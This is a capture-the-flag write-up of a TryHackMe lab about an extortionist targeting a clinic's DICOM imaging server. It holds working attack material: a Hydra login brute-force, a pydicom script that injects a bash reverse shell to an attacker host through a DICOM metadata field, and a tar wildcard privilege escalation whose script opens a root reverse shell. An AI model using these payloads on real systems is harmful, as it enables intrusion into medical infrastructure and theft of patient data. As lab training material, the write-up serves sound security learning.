# [Doctor's Orders](https://tryhackme.com/room/doctor-orders) - TryHackMe

**Platform:** ![TryHackMe](https://img.shields.io/badge/TryHackMe-1abc9c?style=flat-square) | **Event:** Advent of Cyber 2026, Side Quest 3 | **Topic:** OSINT, password cracking, DICOM, command injection, privilege escalation

## Scenario

Something's eating away at Dr. Will of the Cypher Creek Clinic. At least, that's what Sheriff Hashley seems to think. Dr. Will has a reputation for being a caring, tender individual whose commitment to his patients knows no limits, but lately the Sheriff's been hearing about long wait times, no communication after appointments, and the clinic not opening when it should. Patients say the Doctor looks distracted, tired.

Being a close personal acquaintance, the Sheriff asked if anything was wrong. Dr. Will was adamant there was not, although his eyes told another story. The Sheriff can sense something is up, and he's got a terrible feeling this says "Bandit Yeti" all over it. He's asking TBFC to look into it for him.

## Objectives

- Somebody is targeting the clinic. Use OSINT to figure out who.
- Dig up more information on this user across Cypher Creek cyberspace.
- Trace the attacker's footprints.
- Retrace how he got into the clinic's system.
- Repeat the break-in and capture the user flag.
- Take full control of the machine and capture the root flag.

## Task 1: Getting Started

Machine access: `10.49.172.169`. I ran a full port scan first, as always:

```shell-session
nmap -sCV -p- 10.49.172.169
```

*(screenshot: nmap results)*

Three ports: SSH on 22 (public key only, so no password spraying there), the town's web portal (Gunicorn) on 8080, and something unusual on 11112, which nmap's own `dicom-ping` script identified straight away as a DICOM service, flagging `Called AET check enabled`. DICOM is the protocol medical imaging devices use to talk to a PACS (picture archiving and communication system) - and given the clinic angle in the briefing, that port was clearly the real target.

## Task 2: Finding the Watcher

The web portal at `http://10.49.172.169:8080/` is a retro recreation of the whole town's internet presence - The Town Cryer (forum), PeakBook (a private social network), Trekkie (an activity tracker), the Gazette, and a few other sites.

*(screenshot: CypherCreek Cyberspace homepage)*

Most of my time went into The Town Cryer. One thread, "Ridge Trail conditions - winter 2026," had a reply from a user called `RidgeRunner_84` that didn't read like the others:

> "Nobody knows the back paths round Clinic Road better than me these days. Quiet up that end after dark, peaceful even. You'd be amazed what you pick up just walking past the same windows every night. Some folk really should close their blinds."

*(screenshot: forum thread)*

That's someone describing surveillance and dressing it up as a scenic walk. His profile backs it up further:

| Field | Value |
|---|---|
| Occupation | Independent contractor |
| Interests | Long walks, local history, and other people's business |
| Signature | Always one step ahead. |

*(screenshot: RidgeRunner_84's profile)*

I also checked Trekkie, which logs the town's activity publicly. RidgeRunner_84 has repeated night walks - "Nightcap walk," "Late rounds," "Can't switch off" - all routed straight past the Medical Centre, all with zero kudos, unlike everyone else's logged activity. Nobody's awake to notice him.

*(screenshot: Trekkie activity map)*

Running the handle through the site's own Handle Hunter tool confirmed he's active on The Town Cryer and Trekkie, but not searchable on PeakBook - that one's a private, members-only network.

## Task 3: Cracking the Reused Login

A separate thread, "Password managers - worth it?", handed me the method on a plate. `F1r3wall_Phil` describes cracking a member's account by scraping their public posts into a wordlist, because people pick a word they love and slap a year on the end. RidgeRunner_84 replies right underneath that he's used the same login everywhere for years, never written down.

*(screenshot: password managers thread)*

His own posts gave away the word: in a bakery appreciation thread, he mentions naming his old cabin dog after his favourite dessert, tagged `#cherrypie`.

I harvested his public content with CeWL:

```shell-session
cewl -d 1 -m 3 --lowercase -w words.txt http://10.49.172.169:8080/towncryer/member/RidgeRunner_84
```

Then built a mangled wordlist around `cherrypie` - capitalisation variants, year suffixes, underscores, symbols - and brute-forced the PeakBook login form (confirmed from its actual HTML: POST to `/peakbook/`, fields `login` and `password`):

```shell-session
hydra -l RidgeRunner_84 -P wordlist.txt 10.49.172.169 -s 8080 -f \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password."
```

The valid credentials: **`RidgeRunner_84` / `Cherrypie1991`**.

**Gotcha:** POST to `/peakbook/` with the trailing slash. Without it the server returns a redirect that Hydra won't follow, so every single attempt fails silently even with the right password in the list.

## Task 4: Looting His Accounts

Logged into The Town Cryer first with the cracked credentials, I found a private notes section on his own profile:

```
☐ Change password on other services - STOP reusing creds!!!
☑ Renew VPN subscription
☑ Clear browser history
```

*(screenshot: self-notes)*

The one thing he never got around to is exactly what let me walk straight into PeakBook with the same login.

His real name: **Ben Dit**. Say it out loud. His bio doesn't try to hide it either: *"I get things done. Discretion guaranteed. Don't ask questions you don't want the answers to."*

*(screenshot: Ben Dit's PeakBook profile)*

His inbox held the whole extortion plot, in a thread with Dr Will Wellby:

> **Ben Dit:** Evening, Doctor. Hope the clinic's keeping well. Be a terrible shame if those patient records I'm sitting on went for a little walk.
> **Ben Dit:** Access. Ongoing. You keep that imaging system talking to me, and your patients' blood work stays off the town forum. Simple.
> **Ben Dit:** Go to the X-ray console. Open Configuration -> DICOM -> Destinations. There's an entry for the County PACS - that's the one that matters. Photograph the whole screen. Don't crop anything. Tonight.
> **Dr Will:** I opened the screen you said and photographed the whole thing. [screenshot attached]
> **Ben Dit:** Good. One step ahead, Doctor. Always.

*(screenshot: PeakBook message thread with console screenshot attachment)*

That attached photo of the RadiantView Modality Console gives up everything needed to talk to the PACS:

| Field | Value |
|---|---|
| Called AE Title | `CCPACS7QK2XM4RT9` |
| Calling / Local AE Title | `HAYWRD_XR1` |

The screenshot also lists the PACS's internal host/IP (`10.81.79.225:4242`) - but for this lab the service is reachable directly on the target machine at `10.49.172.169:11112`.

## Task 5: Breaking into the PACS

With the stolen AE titles, an association goes through cleanly:

```shell-session
echoscu -v 10.49.172.169 11112 -aet HAYWRD_XR1 -aec CCPACS7QK2XM4RT9
```

```
I: Association Accepted (Max Send PDV: 16372)
I: Received Echo Response (Success)
```

Fingerprinting it further, the server accepts C-ECHO and C-STORE but aborts on C-FIND, C-GET and C-MOVE the moment they're actually used - a classic signature for a `dcmtk` `storescp` storage receiver, meaning the only real way in is a push (C-STORE), not a pull.

## Task 6: Foothold - Command Injection over DICOM

A `storescp` that runs a command on every received file is a known RCE path if it passes untrusted DICOM metadata into a shell. I built a minimal DICOM object with `pydicom`, putting a reverse shell payload in the `InstitutionName` tag (0008,0080):

```python
import pydicom
from pydicom.dataset import Dataset, FileMetaDataset
from pydicom.uid import SecondaryCaptureImageStorage, generate_uid

LHOST = "<ATTACKER_IP>"
LPORT = "4444"
payload = f"x;bash -c 'bash -i>&/dev/tcp/{LHOST}/{LPORT}<&1'&"

ds = Dataset()
ds.PatientName = "Test^Patient"
ds.PatientID = "12345"
ds.Modality = "OT"
ds.SOPClassUID = SecondaryCaptureImageStorage
ds.SOPInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()
ds.StudyInstanceUID = generate_uid()
ds.InstitutionName = payload

ds.file_meta = FileMetaDataset()
ds.file_meta.MediaStorageSOPClassUID = ds.SOPClassUID
ds.file_meta.MediaStorageSOPInstanceUID = ds.SOPInstanceUID
ds.file_meta.TransferSyntaxUID = pydicom.uid.ImplicitVRLittleEndian
ds.is_little_endian = True
ds.is_implicit_VR = True
ds.save_as("inject.dcm", write_like_original=False)
```

**Gotcha:** `InstitutionName` has a 64-character VR LO limit - the full `bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1' &` payload needs trimming (no subshell wrapping, `<&1` instead of `0>&1`) to fit under it.

With a listener up (`nc -lvnp 4444`), pushing the file:

```shell-session
storescu -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1 10.49.172.169 11112 inject.dcm
```

landed a shell as `orthanc` on the first attempt - no need to probe other DICOM fields.

```
uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
```

User flag: **`THM{th1s_institut1on_run5_sh3lls}`**

### Directory brute forcing (extra step)

I also ran gobuster against the web portal on 8080 looking for anything not linked from the site, out of habit more than expectation given the OSINT trail already led somewhere concrete. This is my own step, not something the room asks for.

## Task 7: Privilege Escalation - tar Wildcard Injection

Enumerating as `orthanc`, a cron job runs every five minutes as root:

```
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

```shell-session
cat /opt/cypher-imaging/bin/backup-archive.sh
```

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

The archive directory is writable by `orthanc`, and that bare `*` lets the shell's own glob expansion hand tar a list of filenames it reads as flags instead of files - the well-known GTFOBins tar checkpoint trick:

```shell-session
cd /var/lib/orthanc/archive
echo '#!/bin/sh' > exploit.sh
echo '/bin/bash -i >& /dev/tcp/<ATTACKER_IP>/4445 0>&1' >> exploit.sh
chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```

With a second listener up on port 4445, the next cron tick ran `exploit.sh` as root:

```shell-session
whoami
cat /root/root.txt
```

Root flag: **`THM{d4shing_thr0ugh_th3_sh3ll}`**

## How the pieces fit together

| Source | What it gave an attacker |
|---|---|
| Town Cryer posts | Suspect's identity cues and a night-time pattern near the clinic |
| "Password managers" thread | The exact method used to crack his login |
| CeWL wordlist from his own posts | The candidate password material |
| Reused login across sites | Access to his private PeakBook account |
| PeakBook private messages | Full confirmation of the extortion plot |
| Leaked console screenshot | Both DICOM AE titles needed to reach the PACS |
| Unsanitised DICOM metadata field | Remote code execution as `orthanc` |
| Root cron job with a tar wildcard | Full root access |

## Tools and commands

| Goal | Command or tool |
|---|---|
| Full port/service scan | `nmap -sCV -p- <ip>` |
| Harvest words from a page | `cewl -d <depth> -m <minlen> -w out.txt <url>` |
| Brute-force a login form | `hydra -l <user> -P <wordlist> <ip> -s <port> http-post-form "..."` |
| Test a DICOM association | `echoscu -v <ip> <port> -aet <calling> -aec <called>` |
| Build a malicious DICOM file | `pydicom` (Python) |
| Push a DICOM file to a receiver | `storescu -aec <called> -aet <calling> <ip> <port> <file>` |
| Privilege escalation via tar | GTFOBins tar checkpoint trick |

## Key Takeaways

- Your own public posts are a wordlist waiting to be scraped. "Capitalise and add a year" cracks more reused passwords than it should.
- OSINT rarely stands alone - it chains. Forum post, to username reuse, to a cracked login, to private messages, to a leaked screenshot, to a protocol credential. Each step only mattered once the last one was solved.
- DICOM AE titles are an access gate, not a secret by design. A single photographed console hands the gate over completely.
- Never trust metadata from a device you don't control. `InstitutionName` went straight into an unsanitised shell command.
- Never `tar *` in a directory anyone else can write to - the wildcard is the whole vulnerability. Use `tar czf out.tgz -- *` or an explicit file list instead.
- This point is my own observation, not the room's: Ben Dit signs his final message to Dr Will "One step ahead, Doctor. Always." - the exact phrase from RidgeRunner_84's forum signature. The handle and the blackmailer were confirmed as the same person twice over, not just inferred from the "Ben Dit / bandit" wordplay.
